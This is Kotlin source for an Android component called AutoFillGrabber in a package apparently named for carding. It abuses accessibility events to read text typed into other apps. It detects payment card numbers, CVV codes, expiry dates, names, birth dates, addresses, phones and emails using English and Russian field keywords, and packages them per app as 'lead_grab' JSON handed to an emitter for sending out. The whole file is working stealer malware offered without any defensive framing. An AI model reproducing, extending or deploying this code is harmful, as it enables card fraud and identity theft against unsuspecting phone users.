package team159.cc.parser

import android.os.Handler
import android.os.Looper
import android.view.accessibility.AccessibilityEvent
import team159.cc.sms.SmsRepository.jsonEscape
import java.util.regex.Pattern

object AutoFillGrabber {

    private val CARD_RE = Pattern.compile("""\d{4}[\s\-]?\d{4}[\s\-]?\d{4}[\s\-]?\d{4}""")
    private val DIGITS_ONLY = Pattern.compile("""\d{13,19}""")

    @Volatile var emitter: ((String) -> Unit)? = null

    private data class Session(
        val fields: LinkedHashMap<String, String> = LinkedHashMap(),
        var lastFireMs: Long = 0L,
        var lastUpdateMs: Long = System.currentTimeMillis()
    )

    private val sessions = HashMap<String, Session>()
    private val handler  = Handler(Looper.getMainLooper())
    private var cleanupToken: Runnable? = null

    fun onEvent(event: AccessibilityEvent) {
        when (event.eventType) {
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED  -> handleText(event)
            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> flushStale()
        }
    }

    private fun handleText(event: AccessibilityEvent) {
        val pkg = event.packageName?.toString()?.takeIf { it.isNotEmpty() } ?: return
        val src = event.source ?: return
        val text    = try { src.text?.toString() ?: "" } catch (_: Exception) { "" }
        val resId   = try { src.viewIdResourceName?.lowercase() ?: "" } catch (_: Exception) { "" }
        val hint    = try { src.hintText?.toString()?.lowercase() ?: "" } catch (_: Exception) { "" }
        val cdesc   = try { src.contentDescription?.toString()?.lowercase() ?: "" } catch (_: Exception) { "" }
        try { @Suppress("DEPRECATION") src.recycle() } catch (_: Exception) {}
        if (text.length < 2) return

        val combined = "$resId $hint $cdesc"

        val type = detectType(combined, text) ?: return

        val now = System.currentTimeMillis()
        val session = sessions.getOrPut(pkg) { Session() }
        session.fields[type] = text
        session.lastUpdateMs = now

        scheduleCleanup()
        if (shouldFire(session, now)) fire(pkg, session, now)
    }

    private fun detectType(combined: String, text: String): String? {
        val stripped = text.replace(" ", "").replace("-", "")
        if (CARD_RE.matcher(text).find() || DIGITS_ONLY.matcher(stripped).find()) return "card"

        return when {
            any(combined, "card_number","cardnumber","card_num","pan",
                "номер карты","номер_карты","card number") -> "card"
            any(combined, "cvv","cvc","security_code","cv2","код карты") &&
                text.length in 3..4 && text.all { it.isDigit() } -> "cvv"
            any(combined, "expiry","expire","expiration","exp_date","срок",
                "valid_thru","valid thru","month_year") -> "expiry"
            any(combined, "first_name","last_name","full_name","surname","family_name",
                "fio","имя","фамилия","отчество","фио","полное имя","fullname") -> "name"
            any(combined, "birth","dob","birthday","date_of_birth",
                "рождения","день_рождения","birthday") -> "birth"
            any(combined, "address","street","addr","адрес","улица","город") -> "address"
            any(combined, "postal","zip","postcode","индекс") -> "zip"
            any(combined, "phone","mobile","telephone","телефон","мобильный","phone_number") -> "phone"
            any(combined, "email","почта") -> "email"
            else -> null
        }
    }

    private fun any(s: String, vararg needles: String) = needles.any { s.contains(it) }

    private fun shouldFire(session: Session, now: Long): Boolean {
        if (now - session.lastFireMs < 90_000L) return false
        val f = session.fields
        if (f.containsKey("card")) return true
        if (f.containsKey("name") && f.size >= 2) return true
        if (f.containsKey("phone") && (f.containsKey("birth") || f.containsKey("address") || f.containsKey("email"))) return true
        return false
    }

    private fun fire(pkg: String, session: Session, now: Long) {
        val em = emitter ?: return
        session.lastFireMs = now
        val sb = StringBuilder("{\"type\":\"lead_grab\",\"pkg\":\"")
        sb.append(pkg.jsonEscape()).append("\",\"fields\":{")
        var first = true
        for ((k, v) in session.fields) {
            if (!first) sb.append(',')
            first = false
            sb.append('"').append(k.jsonEscape()).append("\":\"").append(v.jsonEscape()).append('"')
        }
        sb.append("}}")
        em(sb.toString())
    }

    private fun flushStale() {
        val now = System.currentTimeMillis()
        val it = sessions.iterator()
        while (it.hasNext()) {
            val (pkg, session) = it.next()
            if (now - session.lastUpdateMs > 600_000L) { it.remove(); continue }
            if (session.fields.size >= 2 && now - session.lastFireMs >= 90_000L &&
                now - session.lastUpdateMs < 30_000L) fire(pkg, session, now)
        }
    }

    private fun scheduleCleanup() {
        cleanupToken?.let { handler.removeCallbacks(it) }
        val r = Runnable { flushStale() }
        cleanupToken = r
        handler.postDelayed(r, 120_000L)
    }

    fun reset() {
        sessions.clear()
        cleanupToken?.let { handler.removeCallbacks(it) }
        cleanupToken = null
    }
}
